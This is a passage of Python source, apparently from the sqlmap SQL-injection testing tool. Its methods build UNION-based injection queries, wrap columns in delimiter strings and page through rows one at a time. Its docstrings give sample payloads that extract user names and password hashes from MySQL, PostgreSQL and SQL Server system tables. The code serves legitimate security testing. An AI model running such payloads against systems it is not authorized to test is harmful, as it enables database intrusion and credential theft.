        Does a field preprocessing (if needed) based on its type (e.g. image to text)
        Note: used primarily in dumping of custom tables
        """

        retVal = field
        if conf.db and table and table.startswith("%s." % conf.db):
            table = table[len(conf.db):].strip('.')
        try:
            columns = kb.data.cachedColumns[safeSQLIdentificatorNaming(conf.db)][safeSQLIdentificatorNaming(table, True)]
            for name, type_ in columns.items():
                type_ = re.sub(r"\(.*| NOT NULL\Z", "", type_.upper()) if type_ else type_  # e.g. array(integer)
                if type_ and type_ in DUMP_DATA_PREPROCESS.get(Backend.getDbms(), {}) and name == field and not (conf.direct and type_ in ("FLOAT", "REAL")):
                    retVal = DUMP_DATA_PREPROCESS[Backend.getDbms()][type_].replace("%s", name)
                    break
        except KeyError:
            pass
        return retVal

    @staticmethod
    def _collapseFieldDelimiterSpace(query):
        """
        Collapses ", " into "," to normalize the column-list delimiter, but ONLY outside
        single/double quoted string literals, so a comma-space inside a literal (e.g. in a
        WHERE clause: name='John, Jr') is preserved verbatim. The quote/escape handling
        mirrors splitFields()/zeroDepthSearch().

        >>> Agent._collapseFieldDelimiterSpace("SELECT a, b FROM t")
        'SELECT a,b FROM t'
        >>> Agent._collapseFieldDelimiterSpace("SELECT a, b FROM t WHERE name='John, Jr'")
        "SELECT a,b FROM t WHERE name='John, Jr'"
        """

        retVal = []
        quote = None
        index = 0
        length = len(query)

        while index < length:
            char = query[index]
            if quote:
                retVal.append(char)
                if char == quote:
                    if index + 1 < length and query[index + 1] == quote:  # escaped quote (e.g. '')
                        retVal.append(query[index + 1])
                        index += 2
                        continue
                    else:
                        quote = None
            elif char in ('"', "'"):
                quote = char
                retVal.append(char)
            elif char == ',' and index + 1 < length and query[index + 1] == ' ':
                retVal.append(',')  # keep the delimiter, drop the single trailing space
                index += 2
                continue
            else:
                retVal.append(char)
            index += 1

        return "".join(retVal)

    def concatQuery(self, query, unpack=True):
        """
        Take in input a query string and return its processed nulled,
        casted and concatenated query string.

        Examples:

        MySQL input:  SELECT user, password FROM mysql.user
        MySQL output: CONCAT('mMvPxc',IFNULL(CAST(user AS CHAR(10000)), ' '),'nXlgnR',IFNULL(CAST(password AS CHAR(10000)), ' '),'YnCzLl') FROM mysql.user

        PostgreSQL input:  SELECT usename, passwd FROM pg_shadow
        PostgreSQL output: 'HsYIBS'||COALESCE(CAST(usename AS CHARACTER(10000)), ' ')||'KTBfZp'||COALESCE(CAST(passwd AS CHARACTER(10000)), ' ')||'LkhmuP' FROM pg_shadow

        Oracle input:  SELECT COLUMN_NAME, DATA_TYPE FROM SYS.ALL_TAB_COLUMNS WHERE TABLE_NAME='USERS'
        Oracle output: 'GdBRAo'||NVL(CAST(COLUMN_NAME AS VARCHAR(4000)), ' ')||'czEHOf'||NVL(CAST(DATA_TYPE AS VARCHAR(4000)), ' ')||'JVlYgS' FROM SYS.ALL_TAB_COLUMNS WHERE TABLE_NAME='USERS'

        Microsoft SQL Server input:  SELECT name, master.dbo.fn_varbintohexstr(password) FROM master..sysxlogins
        Microsoft SQL Server output: 'QQMQJO'+ISNULL(CAST(name AS VARCHAR(8000)), ' ')+'kAtlqH'+ISNULL(CAST(master.dbo.fn_varbintohexstr(password) AS VARCHAR(8000)), ' ')+'lpEqoi' FROM master..sysxlogins

        @param query: query string to be processed
        @type query: C{str}

        @return: query string nulled, casted and concatenated
        @rtype: C{str}
        """

        if unpack:
            concatenatedQuery = ""
            query = self._collapseFieldDelimiterSpace(query)
            fieldsSelectFrom, fieldsSelect, fieldsNoSelect, fieldsSelectTop, fieldsSelectCase, _, fieldsToCastStr, fieldsExists = self.getFields(query)
            castedFields = self.nullCastConcatFields(fieldsToCastStr)
            concatenatedQuery = self.replaceField(query, fieldsToCastStr, castedFields)
        else:
            return query

        if Backend.isDbms(DBMS.MYSQL):
            if fieldsExists:
                concatenatedQuery = concatenatedQuery.replace("SELECT ", "CONCAT('%s'," % kb.chars.start, 1)
                concatenatedQuery += ",'%s')" % kb.chars.stop
            elif fieldsSelectCase:
                concatenatedQuery = concatenatedQuery.replace("SELECT ", "CONCAT('%s'," % kb.chars.start, 1)
                concatenatedQuery += ",'%s')" % kb.chars.stop
            elif fieldsSelectFrom:
                _ = unArrayizeValue(zeroDepthSearch(concatenatedQuery, " FROM "))
                concatenatedQuery = "%s,'%s')%s" % (concatenatedQuery[:_].replace("SELECT ", "CONCAT('%s'," % kb.chars.start, 1), kb.chars.stop, concatenatedQuery[_:])
            elif fieldsSelect:
                concatenatedQuery = concatenatedQuery.replace("SELECT ", "CONCAT('%s'," % kb.chars.start, 1)
                concatenatedQuery += ",'%s')" % kb.chars.stop
            elif fieldsNoSelect:
                concatenatedQuery = "CONCAT('%s',%s,'%s')" % (kb.chars.start, concatenatedQuery, kb.chars.stop)

        elif Backend.getIdentifiedDbms() in (DBMS.PGSQL, DBMS.ORACLE, DBMS.SQLITE, DBMS.DB2, DBMS.FIREBIRD, DBMS.HSQLDB, DBMS.H2, DBMS.MONETDB, DBMS.DERBY, DBMS.VERTICA, DBMS.MCKOI, DBMS.PRESTO, DBMS.ALTIBASE, DBMS.MIMERSQL, DBMS.CRATEDB, DBMS.CUBRID, DBMS.CACHE, DBMS.EXTREMEDB, DBMS.FRONTBASE, DBMS.RAIMA, DBMS.VIRTUOSO, DBMS.SNOWFLAKE, DBMS.SPANNER, DBMS.HANA, DBMS.INFORMIX):
            if fieldsExists:
                concatenatedQuery = concatenatedQuery.replace("SELECT ", "'%s'||" % kb.chars.start, 1)
                concatenatedQuery += "||'%s'" % kb.chars.stop
            elif fieldsSelectCase:
                concatenatedQuery = concatenatedQuery.replace("SELECT ", "'%s'||(SELECT " % kb.chars.start, 1)
                concatenatedQuery += ")||'%s'" % kb.chars.stop
            elif fieldsSelectFrom:
                concatenatedQuery = concatenatedQuery.replace("SELECT ", "'%s'||" % kb.chars.start, 1)
                _ = unArrayizeValue(zeroDepthSearch(concatenatedQuery, " FROM "))
                concatenatedQuery = "%s||'%s'%s" % (concatenatedQuery[:_], kb.chars.stop, concatenatedQuery[_:])
                concatenatedQuery = re.sub(r"('%s'\|\|)(.+?)(%s)" % (kb.chars.start, re.escape(castedFields)), r"\g<2>\g<1>\g<3>", concatenatedQuery)
            elif fieldsSelect:
                concatenatedQuery = concatenatedQuery.replace("SELECT ", "'%s'||" % kb.chars.start, 1)
                concatenatedQuery += "||'%s'" % kb.chars.stop
            elif fieldsNoSelect:
                concatenatedQuery = "'%s'||%s||'%s'" % (kb.chars.start, concatenatedQuery, kb.chars.stop)

        elif Backend.getIdentifiedDbms() in (DBMS.MSSQL, DBMS.SYBASE):
            if fieldsExists:
                concatenatedQuery = concatenatedQuery.replace("SELECT ", "'%s'+" % kb.chars.start, 1)
                concatenatedQuery += "+'%s'" % kb.chars.stop
            elif fieldsSelectTop:
                topNum = fieldsSelectTop.group(1)
                concatenatedQuery = concatenatedQuery.replace("SELECT TOP%s " % topNum, "TOP%s '%s'+" % (topNum, kb.chars.start), 1)
                concatenatedQuery = concatenatedQuery.replace(" FROM ", "+'%s' FROM " % kb.chars.stop, 1)
            elif fieldsSelectCase:
                concatenatedQuery = concatenatedQuery.replace("SELECT ", "'%s'+" % kb.chars.start, 1)
                concatenatedQuery += "+'%s'" % kb.chars.stop
            elif fieldsSelectFrom:
                concatenatedQuery = concatenatedQuery.replace("SELECT ", "'%s'+" % kb.chars.start, 1)
                _ = unArrayizeValue(zeroDepthSearch(concatenatedQuery, " FROM "))
                concatenatedQuery = "%s+'%s'%s" % (concatenatedQuery[:_], kb.chars.stop, concatenatedQuery[_:])
            elif fieldsSelect:
                concatenatedQuery = concatenatedQuery.replace("SELECT ", "'%s'+" % kb.chars.start, 1)
                concatenatedQuery += "+'%s'" % kb.chars.stop
            elif fieldsNoSelect:
                concatenatedQuery = "'%s'+%s+'%s'" % (kb.chars.start, concatenatedQuery, kb.chars.stop)

        elif Backend.isDbms(DBMS.ACCESS):
            if fieldsExists:
                concatenatedQuery = concatenatedQuery.replace("SELECT ", "'%s'&" % kb.chars.start, 1)
                concatenatedQuery += "&'%s'" % kb.chars.stop
            elif fieldsSelectTop:
                topNum = fieldsSelectTop.group(1)
                concatenatedQuery = concatenatedQuery.replace("SELECT TOP%s " % topNum, "TOP%s '%s'&" % (topNum, kb.chars.start), 1)
                _ = unArrayizeValue(zeroDepthSearch(concatenatedQuery, " FROM "))
                concatenatedQuery = "%s&'%s'%s" % (concatenatedQuery[:_], kb.chars.stop, concatenatedQuery[_:])
            elif fieldsSelectCase:
                concatenatedQuery = concatenatedQuery.replace("SELECT ", "'%s'&(SELECT " % kb.chars.start, 1)
                concatenatedQuery += ")&'%s'" % kb.chars.stop
            elif fieldsSelectFrom:
                concatenatedQuery = concatenatedQuery.replace("SELECT ", "'%s'&" % kb.chars.start, 1)
                _ = unArrayizeValue(zeroDepthSearch(concatenatedQuery, " FROM "))
                concatenatedQuery = "%s&'%s'%s" % (concatenatedQuery[:_], kb.chars.stop, concatenatedQuery[_:])
            elif fieldsSelect:
                concatenatedQuery = concatenatedQuery.replace("SELECT ", "'%s'&" % kb.chars.start, 1)
                concatenatedQuery += "&'%s'" % kb.chars.stop
            elif fieldsNoSelect:
                concatenatedQuery = "'%s'&%s&'%s'" % (kb.chars.start, concatenatedQuery, kb.chars.stop)

        else:
            warnMsg = "applying generic concatenation (CONCAT)"
            singleTimeWarnMessage(warnMsg)

            if FROM_DUMMY_TABLE.get(Backend.getIdentifiedDbms()):
                _ = re.sub(r"(?i)%s\Z" % re.escape(FROM_DUMMY_TABLE[Backend.getIdentifiedDbms()]), "", concatenatedQuery)
                if _ != concatenatedQuery:
                    concatenatedQuery = _
                    fieldsSelectFrom = None

            if fieldsExists:
                concatenatedQuery = concatenatedQuery.replace("SELECT ", "CONCAT(CONCAT('%s'," % kb.chars.start, 1)
                concatenatedQuery += "),'%s')" % kb.chars.stop
            elif fieldsSelectCase:
                concatenatedQuery = concatenatedQuery.replace("SELECT ", "CONCAT(CONCAT('%s'," % kb.chars.start, 1)
                concatenatedQuery += "),'%s')" % kb.chars.stop
            elif fieldsSelectFrom or fieldsSelect or fieldsNoSelect:
                fromTable = ""

                _ = unArrayizeValue(zeroDepthSearch(concatenatedQuery, " FROM "))
                if _:
                    concatenatedQuery, fromTable = concatenatedQuery[:_], concatenatedQuery[_:]

                concatenatedQuery = re.sub(r"(?i)\ASELECT ", "", concatenatedQuery)
                replacement = "'%s',%s,'%s'" % (kb.chars.start, concatenatedQuery, kb.chars.stop)
                chars = [_ for _ in replacement]

                count = 0
                for index in zeroDepthSearch(replacement, ',')[1:]:
                    chars[index] = "),"
                    count += 1

                replacement = "CONCAT(%s%s)" % ("CONCAT(" * count, "".join(chars))
                concatenatedQuery = "%s%s" % (replacement, fromTable)
            elif fieldsSelect:
                concatenatedQuery = concatenatedQuery.replace("SELECT ", "CONCAT(CONCAT('%s'," % kb.chars.start, 1)
                concatenatedQuery += "),'%s')" % kb.chars.stop

        return concatenatedQuery

    def forgeUnionQuery(self, query, position, count, comment, prefix, suffix, char, where, multipleUnions=None, limited=False, fromTable=None, collate=False):
        """
        Take in input a query (pseudo query) string and return its
        processed UNION ALL SELECT query.

        Examples:

        MySQL input:  CONCAT(CHAR(120,121,75,102,103,89),IFNULL(CAST(user AS CHAR(10000)), CHAR(32)),CHAR(106,98,66,73,109,81),IFNULL(CAST(password AS CHAR(10000)), CHAR(32)),CHAR(105,73,99,89,69,74)) FROM mysql.user
        MySQL output:  UNION ALL SELECT NULL, CONCAT(CHAR(120,121,75,102,103,89),IFNULL(CAST(user AS CHAR(10000)), CHAR(32)),CHAR(106,98,66,73,109,81),IFNULL(CAST(password AS CHAR(10000)), CHAR(32)),CHAR(105,73,99,89,69,74)), NULL FROM mysql.user-- AND 7488=7488

        PostgreSQL input:  (CHR(116)||CHR(111)||CHR(81)||CHR(80)||CHR(103)||CHR(70))||COALESCE(CAST(usename AS CHARACTER(10000)), (CHR(32)))||(CHR(106)||CHR(78)||CHR(121)||CHR(111)||CHR(84)||CHR(85))||COALESCE(CAST(passwd AS CHARACTER(10000)), (CHR(32)))||(CHR(108)||CHR(85)||CHR(122)||CHR(85)||CHR(108)||CHR(118)) FROM pg_shadow
        PostgreSQL output:  UNION ALL SELECT NULL, (CHR(116)||CHR(111)||CHR(81)||CHR(80)||CHR(103)||CHR(70))||COALESCE(CAST(usename AS CHARACTER(10000)), (CHR(32)))||(CHR(106)||CHR(78)||CHR(121)||CHR(111)||CHR(84)||CHR(85))||COALESCE(CAST(passwd AS CHARACTER(10000)), (CHR(32)))||(CHR(108)||CHR(85)||CHR(122)||CHR(85)||CHR(108)||CHR(118)), NULL FROM pg_shadow-- AND 7133=713

        Oracle input:  (CHR(109)||CHR(89)||CHR(75)||CHR(109)||CHR(85)||CHR(68))||NVL(CAST(COLUMN_NAME AS VARCHAR(4000)), (CHR(32)))||(CHR(108)||CHR(110)||CHR(89)||CHR(69)||CHR(122)||CHR(90))||NVL(CAST(DATA_TYPE AS VARCHAR(4000)), (CHR(32)))||(CHR(89)||CHR(80)||CHR(98)||CHR(77)||CHR(80)||CHR(121)) FROM SYS.ALL_TAB_COLUMNS WHERE TABLE_NAME=(CHR(85)||CHR(83)||CHR(69)||CHR(82)||CHR(83))
        Oracle output:  UNION ALL SELECT NULL, (CHR(109)||CHR(89)||CHR(75)||CHR(109)||CHR(85)||CHR(68))||NVL(CAST(COLUMN_NAME AS VARCHAR(4000)), (CHR(32)))||(CHR(108)||CHR(110)||CHR(89)||CHR(69)||CHR(122)||CHR(90))||NVL(CAST(DATA_TYPE AS VARCHAR(4000)), (CHR(32)))||(CHR(89)||CHR(80)||CHR(98)||CHR(77)||CHR(80)||CHR(121)), NULL FROM SYS.ALL_TAB_COLUMNS WHERE TABLE_NAME=(CHR(85)||CHR(83)||CHR(69)||CHR(82)||CHR(83))-- AND 6738=6738

        Microsoft SQL Server input:  (CHAR(74)+CHAR(86)+CHAR(106)+CHAR(116)+CHAR(116)+CHAR(108))+ISNULL(CAST(name AS VARCHAR(8000)), (CHAR(32)))+(CHAR(89)+CHAR(87)+CHAR(116)+CHAR(100)+CHAR(106)+CHAR(74))+ISNULL(CAST(master.dbo.fn_varbintohexstr(password) AS VARCHAR(8000)), (CHAR(32)))+(CHAR(71)+CHAR(74)+CHAR(68)+CHAR(66)+CHAR(85)+CHAR(106)) FROM master..sysxlogins
        Microsoft SQL Server output:  UNION ALL SELECT NULL, (CHAR(74)+CHAR(86)+CHAR(106)+CHAR(116)+CHAR(116)+CHAR(108))+ISNULL(CAST(name AS VARCHAR(8000)), (CHAR(32)))+(CHAR(89)+CHAR(87)+CHAR(116)+CHAR(100)+CHAR(106)+CHAR(74))+ISNULL(CAST(master.dbo.fn_varbintohexstr(password) AS VARCHAR(8000)), (CHAR(32)))+(CHAR(71)+CHAR(74)+CHAR(68)+CHAR(66)+CHAR(85)+CHAR(106)), NULL FROM master..sysxlogins-- AND 3254=3254

        @param query: it is a processed query string unescaped to be
        forged within an UNION ALL SELECT statement
        @type query: C{str}

        @param position: it is the NULL position where it is possible
        to inject the query
        @type position: C{int}

        @return: UNION ALL SELECT query string forged
        @rtype: C{str}
        """

        if conf.uFrom:
            fromTable = " FROM %s" % conf.uFrom
        elif not fromTable:
            if kb.tableFrom:
                fromTable = " FROM %s" % kb.tableFrom
            else:
                fromTable = FROM_DUMMY_TABLE.get(Backend.getIdentifiedDbms(), "")

        if query.startswith("SELECT "):
            query = query[len("SELECT "):]

        # On MySQL 8+ the retrieved value (connection collation) cannot be merged in a
        # UNION column with a table column of a different collation (e.g. utf8mb4_0900_ai_ci),
        # raising "Illegal mix of collations". Normalizing the charset and forcing an explicit
        # collation (highest coercibility) wins the merge (Note: skipped for NULL/numeric values).
        # Note: requires the utf8mb4 charset (MySQL >= 5.5.3) used in MYSQL_UNION_VALUE_CAST; on
        # older versions there is no such collation clash to begin with (unknown version => assumed recent).
        # Note: TiDB doesn't have such clashes, while it refuses COLLATE over aggregates (i.e. 'Invalid use of group function')
        collateField = collate and Backend.isDbms(DBMS.MYSQL) and isDBMSVersionAtLeast('5.5.3') is not False and not Backend.isFork(FORK.TIDB)

        def _collate(value):
            return MYSQL_UNION_VALUE_CAST % value if collateField and value and value != NULL and not value.isdigit() else value

        # A fuzzy-discovered per-column type template (kb.unionTemplate, e.g. ['1234', '%s', '5678'])
        # forces type-compatible fillers on strict DBMSes (e.g. Apache Derby, which rejects bare NULL
        # and demands UNION column-type parity); '%s' marks the slot carrying the injected expression.
        template = kb.unionTemplate if isinstance(kb.unionTemplate, (list, tuple)) and len(kb.unionTemplate) == count else None

        values = splitFields(conf.uValues) if conf.uValues else []

        def _columns(value):
            if len(values) == count:
                return ','.join(_.replace(CUSTOM_INJECTION_MARK_CHAR, value) for _ in values)
            elif template is not None:
                return ','.join(_.replace("%s", value) for _ in template)
            else:
                return ','.join(value if _ == position else char for _ in xrange(count))

        unionQuery = self.prefixQuery("UNION ALL SELECT ", prefix=prefix)

        if limited and not Backend.isDbms(DBMS.MAXDB):  # Note: LIMIT is not allowed inside of subqueries there
            unionQuery += _columns(_collate(('(SELECT * FROM (SELECT %s))' if Backend.isDbms(DBMS.INFORMIX) else '(SELECT %s)') % query))    # Note: SKIP and LIMIT are allowed only inside of a derived table there
            unionQuery += fromTable
            unionQuery = self.suffixQuery(unionQuery, comment, suffix)

            return unionQuery
        else:
            _ = zeroDepthSearch(query, " FROM ")
            if _ and Backend.isDbms(DBMS.ACCESS) and re.search(r"(?i)\ATOP\s.+\sORDER BY\s", query):     # Note: otherwise (outer) ordering is being done after the TOP
                query = "qq FROM (SELECT %s AS qq%s)" % (query[:_[0]], query[_[0]:])
                _ = [len("qq")]

            if _:
                fromTable = query[_[0]:]

            if fromTable and query.endswith(fromTable):
                query = query[:-len(fromTable)]

        topNumRegex = re.search(r"\ATOP\s+([\d]+)\s+", query, re.I)
        if topNumRegex:
            topNum = topNumRegex.group(1)
            query = query[len("TOP %s " % topNum):]
            unionQuery += "TOP %s " % topNum

        # Note: allowed only at the beginning (e.g. not in 'NULL,DISTINCT(name)')
        elif re.search(r"(?i)\ADISTINCT\(", query):
            query = query[len("DISTINCT"):]
            unionQuery += "DISTINCT "

        intoFileRegExp = re.search(r"(\s+INTO (DUMP|OUT)FILE\s+'(.+?)')", query, re.I)

        if intoFileRegExp:
            infoFile = intoFileRegExp.group(1)
            query = query[:query.index(infoFile)]

            position = 0
            char = NULL
        else:
            infoFile = None

        if not infoFile:
            query = _collate(query)

        unionQuery += _columns(query)

        if fromTable and not unionQuery.endswith(fromTable):
            unionQuery += fromTable

        if infoFile:
            unionQuery += infoFile

        if multipleUnions:
            unionQuery += " UNION ALL SELECT %s" % _columns(_collate(multipleUnions))

            if fromTable:
                unionQuery += fromTable

        unionQuery = self.suffixQuery(unionQuery, comment, suffix)

        return unionQuery

    def limitCondition(self, expression, dump=False):
        startLimit = 0
        stopLimit = None
        limitCond = True
        limitClause = None

        # Note: nested ones (e.g. '... FROM (SELECT ... LIMIT 5) x') limit only the subquery itself
        outer = maskNested(expression)

        topLimit = re.search(r"TOP\s+([\d]+)\s+", outer, re.I)

        # Note: Microsoft SQL Server 2012+ paging (e.g. 'ORDER BY id OFFSET 2 ROWS FETCH NEXT 2 ROWS ONLY')
        offsetFetch = re.search(r"(?i)\s+OFFSET\s+(?P<start>\d+)\s+ROWS?\s+FETCH\s+(?:NEXT|FIRST)\s+(?P<stop>\d+)\s+ROWS?\s+ONLY", outer) if Backend.isDbms(DBMS.MSSQL) else None

        # DBMSes whose paging is a simple appended "LIMIT ... OFFSET ..." (limitQuery '% (1, num)' group,
        # limitregexp 'query2' for a bare LIMIT, groupstart=2/stop=1): a user-supplied LIMIT must be parsed
        # AND stripped here, else limitQuery appends a SECOND LIMIT (e.g. '... LIMIT 3 LIMIT 1 OFFSET n' on
        # ClickHouse) and per-row extraction (blind/error) reads bogus offsets - only UNION was unaffected.
        limitOffsetAppendDbmses = (DBMS.MYSQL, DBMS.PGSQL, DBMS.SQLITE, DBMS.H2, DBMS.CLICKHOUSE, DBMS.CRATEDB, DBMS.SPANNER, DBMS.HANA, DBMS.MONETDB, DBMS.VERTICA, DBMS.PRESTO, DBMS.CUBRID, DBMS.EXTREMEDB, DBMS.SNOWFLAKE, DBMS.HSQLDB, DBMS.CACHE)

        limitRegExp = re.search(queries[Backend.getIdentifiedDbms()].limitregexp.query, outer if Backend.getIdentifiedDbms() in limitOffsetAppendDbmses else expression, re.I)

        if hasattr(queries[Backend.getIdentifiedDbms()].limitregexp, "query2"):
            limitRegExp2 = re.search(queries[Backend.getIdentifiedDbms()].limitregexp.query2, outer, re.I)
        else:
            limitRegExp2 = None

        if (limitRegExp or limitRegExp2 or offsetFetch) or (Backend.getIdentifiedDbms() in (DBMS.MSSQL, DBMS.SYBASE) and topLimit):
            if Backend.getIdentifiedDbms() in limitOffsetAppendDbmses:
                limitGroupStart = queries[Backend.getIdentifiedDbms()].limitgroupstart.query
                limitGroupStop = queries[Backend.getIdentifiedDbms()].limitgroupstop.query

                if limitGroupStart.isdigit():
                    if limitRegExp:
                        startLimit = int(limitRegExp.group(int(limitGroupStart)))
                        stopLimit = limitRegExp.group(int(limitGroupStop))
                    elif limitRegExp2:
                        startLimit = 0
                        # Note: query2 (LIMIT without OFFSET) always has exactly one group (the
                        # count); using limitGroupStart here would IndexError for H2 (groupstart=2)
                        stopLimit = limitRegExp2.group(1)

                # Note: standard 'LIMIT n OFFSET m' (or 'OFFSET m LIMIT n') isn't (fully) covered by limitregexp (e.g. OFFSET was silently ignored on MySQL)
                limitClause = re.search(r"(?i)\s+LIMIT\s+(?P<stop>\d+)\s+OFFSET\s+(?P<start>\d+)", outer) or re.search(r"(?i)\s+OFFSET\s+(?P<start>\d+)\s+LIMIT\s+(?P<stop>\d+)", outer)
                if limitClause:
                    startLimit, stopLimit = int(limitClause.group("start")), limitClause.group("stop")

                limitCond = int(stopLimit) > 1 or Backend.isDbms(DBMS.CACHE)  # Note: LIMIT can't be combined with ORDER BY inside of a subquery there

            elif Backend.getIdentifiedDbms() in (DBMS.MSSQL, DBMS.SYBASE):
                if offsetFetch:
                    startLimit = int(offsetFetch.group("start"))
                    stopLimit = offsetFetch.group("stop")
                    limitCond = int(stopLimit) > 1
                elif limitRegExp:
                    limitGroupStart = queries[Backend.getIdentifiedDbms()].limitgroupstart.query
                    limitGroupStop = queries[Backend.getIdentifiedDbms()].limitgroupstop.query

                    if limitGroupStart.isdigit():
                        startLimit = int(limitRegExp.group(int(limitGroupStart)))

                    stopLimit = limitRegExp.group(int(limitGroupStop))
                    limitCond = int(stopLimit) > 1
                elif topLimit:
                    startLimit = 0
                    stopLimit = int(topLimit.group(1))
                    limitCond = int(stopLimit) > 1
                    if Backend.isDbms(DBMS.SYBASE):     # Note: TOP can't be used inside of a subquery there
                        limitCond = True
                        expression = expression[:topLimit.start()] + expression[topLimit.end():]

            elif Backend.isDbms(DBMS.ORACLE):
                limitCond = False

            elif Backend.isDbms(DBMS.ACCESS):
                stopLimit = int(limitRegExp.group(1))
                limitCond = stopLimit > 1

        # We assume that only queries NOT containing a "LIMIT #, 1"
        # (or equivalent depending on the back-end DBMS) can return
        # multiple entries
        if limitCond:
            if (limitRegExp or limitRegExp2 or offsetFetch) and stopLimit is not None:
                stopLimit = int(stopLimit)

                # From now on we need only the expression until the " LIMIT "
                # (or equivalent, depending on the back-end DBMS) word
                if Backend.getIdentifiedDbms() in limitOffsetAppendDbmses:
                    stopLimit += startLimit
                    if limitClause:
                        _ = limitClause.start()
                    elif outer.find(queries[Backend.getIdentifiedDbms()].limitstring.query) > 0:
                        _ = outer.index(queries[Backend.getIdentifiedDbms()].limitstring.query)
                    else:
                        _ = re.search(r"\bLIMIT\b", outer, re.I).start()
                    expression = expression[:_]

                elif Backend.getIdentifiedDbms() in (DBMS.MSSQL, DBMS.SYBASE):
                    stopLimit += startLimit
                    if offsetFetch:
                        expression = expression[:offsetFetch.start()]
            elif dump:
                if conf.limitStart and conf.limitStop and conf.limitStart > conf.limitStop:  # Note: reversed range (cf. getLimitRange())
                    startLimit, stopLimit = conf.limitStop - 1, conf.limitStart
                else:
                    if conf.limitStart:
                        startLimit = conf.limitStart - 1
                    if conf.limitStop:
                        stopLimit = conf.limitStop

        return expression, limitCond, topLimit, startLimit, stopLimit

    def _exposeFields(self, outer, inner, field=None):
        """
        Returns SELECT parts of the outer and inner (derived table) query, where expressions are being aliased
        """

        # Note: derived table doesn't expose what is inside of expressions (e.g. UPPER(name)), hence, outer ones would end with an error or
        # (if there is a column with the same name in the vulnerable query) silently use the value from there
        fields = splitFields(outer[len("SELECT "):])
        if not re.search(r"(?i)\ASELECT\s+DISTINCT\b", outer) and not (isinstance(field, six.string_types) and field not in fields):
            names, parts = [], []
            for index, part in enumerate(fields):
                name = part
                if re.search(r"(?:\A|\.)\*\Z", part):  # Note: wildcard can't be aliased (e.g. 't.* AS x')
                    name = "*"
                elif not re.search(r"\A([\w$#]+|\"[^\"]+\"|`[^`]+`|\*)\Z", part):
                    match = re.search(r"(?is)\s+AS\s+(\w+|\"[^\"]+\")\Z", part)
                    name = match.group(1) if match else "sqlmap_c%d" % index
                    part = part if match else "%s AS %s" % (part, name)
                names.append(name)
                parts.append(part)
            if isinstance(field, six.string_types):  # Note: the only one being used
                index = fields.index(field)
                names = [names[index]]
                if any(field in _ for _ in fields[:index]):     # Note: first occurrence is the one being replaced afterwards (e.g. "LOWER(a||b),a||b")
                    parts.insert(0, parts.pop(index))
            outer, inner = "SELECT %s" % ','.join(names), "SELECT %s" % ','.join(parts)

        return outer, inner

    def rowKey(self, fields):
        """
        Returns (textual) expression distinguishing rows with the given fields on Microsoft Access, where only 255 characters can be sorted and
        compared (i.e. used are the length and both ends of each value)

        >>> agent.rowKey(["id", "name"])
        "'.'&(MID(id,1,61)&RIGHT(id,61)&LEN(id))&' '&(MID(name,1,61)&RIGHT(name,61)&LEN(name))"
        """

        size = max(1, (254 // len(fields) - 5) // 2)

        return "'.'&%s" % "&' '&".join("(MID(%s,1,%d)&RIGHT(%s,%d)&LEN(%s))" % (_, size, _, size, _) for _ in (re.sub(r"(?i)\s+AS\s+\w+\Z", "", field) for field in fields))

    def limitQuery(self, num, query, field=None, uniqueField=None):
        """
        Take in input a query string and return its limited query string.

        Example:

        Input:  SELECT user FROM mysql.users
        Output: SELECT user FROM mysql.users LIMIT <num>, 1

        @param num: limit number
        @type num: C{int}

        @param query: query to be processed
        @type query: C{str}

        @param field: field within the query
        @type field: C{list}

        @return: limited query string
        @rtype: C{str}
        """

        if " FROM " not in query:
            return query

        limitedQuery = query
        limitStr = queries[Backend.getIdentifiedDbms()].limit.query
        fromIndex = limitedQuery.index(" FROM ")
        untilFrom = limitedQuery[:fromIndex]
        fromFrom = limitedQuery[fromIndex + 1:]
        orderBy = None

        # Note: some DBMSes (e.g. TiDB) return the distinct values in a random order, while (e.g.) blind techniques retrieve the same one with multiple queries
        if limitedQuery.startswith("SELECT DISTINCT(") and len(splitFields(untilFrom[7:])) == 1 and " ORDER BY " not in limitedQuery and Backend.getIdentifiedDbms() in (DBMS.MYSQL, DBMS.PGSQL, DBMS.PRESTO, DBMS.CRATEDB, DBMS.CLICKHOUSE, DBMS.VERTICA, DBMS.HSQLDB):
            limitedQuery += " ORDER BY 1"

        if Backend.getIdentifiedDbms() in (DBMS.MYSQL, DBMS.PGSQL, DBMS.SQLITE, DBMS.VERTICA, DBMS.PRESTO, DBMS.MIMERSQL, DBMS.CUBRID, DBMS.EXTREMEDB, DBMS.DERBY):
            limitStr = queries[Backend.getIdentifiedDbms()].limit.query % (num, 1)
            limitedQuery += " %s" % limitStr

        elif Backend.getIdentifiedDbms() in (DBMS.H2, DBMS.CRATEDB, DBMS.CLICKHOUSE, DBMS.SNOWFLAKE, DBMS.SPANNER, DBMS.HANA):
            limitStr = queries[Backend.getIdentifiedDbms()].limit.query % (1, num)
            limitedQuery += " %s" % limitStr

        elif Backend.getIdentifiedDbms() in (DBMS.ALTIBASE,):
            limitStr = queries[Backend.getIdentifiedDbms()].limit.query % (num + 1, 1)
            limitedQuery += " %s" % limitStr

        elif Backend.getIdentifiedDbms() in (DBMS.FRONTBASE, DBMS.VIRTUOSO, DBMS.INFORMIX):
            limitStr = queries[Backend.getIdentifiedDbms()].limit.query % (num, 1)
            if query.startswith("SELECT "):
                limitedQuery = query.replace("SELECT ", "SELECT %s " % limitStr, 1)

        elif Backend.getIdentifiedDbms() in (DBMS.MONETDB,):
            if field is None:  # e.g. partial UNION and (blind) search
                limitedQuery += " %s" % (limitStr % (1, num))
                if query.startswith("SELECT DISTINCT("):  # Note: LIMIT is not supported inside scalar subqueries
                    limitedQuery = "SELECT x.z FROM (%s)x" % limitedQuery.replace(" FROM ", " AS z FROM ", 1)
                elif query.startswith("SELECT "):
                    names, parts = [], []
                    for index, part in enumerate(splitFields(untilFrom[len("SELECT "):])):
                        match = re.search(r"(?is)\A(?:.+\s+AS\s+)?(\w+|\"[^\"]+\"|\*)\Z", part)
                        names.append(match.group(1) if match else "sqlmap_c%d" % index)
                        parts.append(part if match else "%s AS %s" % (part, names[-1]))
                    limitedQuery = "SELECT %s FROM (SELECT %s %s %s)x" % (','.join(names), ','.join(parts), fromFrom, limitStr % (1, num))
            elif " ORDER BY " in query and " ORDER BY " not in maskNested(query) and re.search(r"\A\w+\Z", field):  # Note: derived table takes care of the order
                limitedQuery = "SELECT x.z FROM (SELECT %s AS z %s %s)x" % (field, fromFrom, limitStr % (1, num))
            elif query.startswith("SELECT ") and field in query:
                index = (zeroDepthSearch(query, " ORDER BY ") or [len(query)])[-1]
                query, order = query[:index], query[index:].strip()  # Note: rows have to be numbered in the requested order
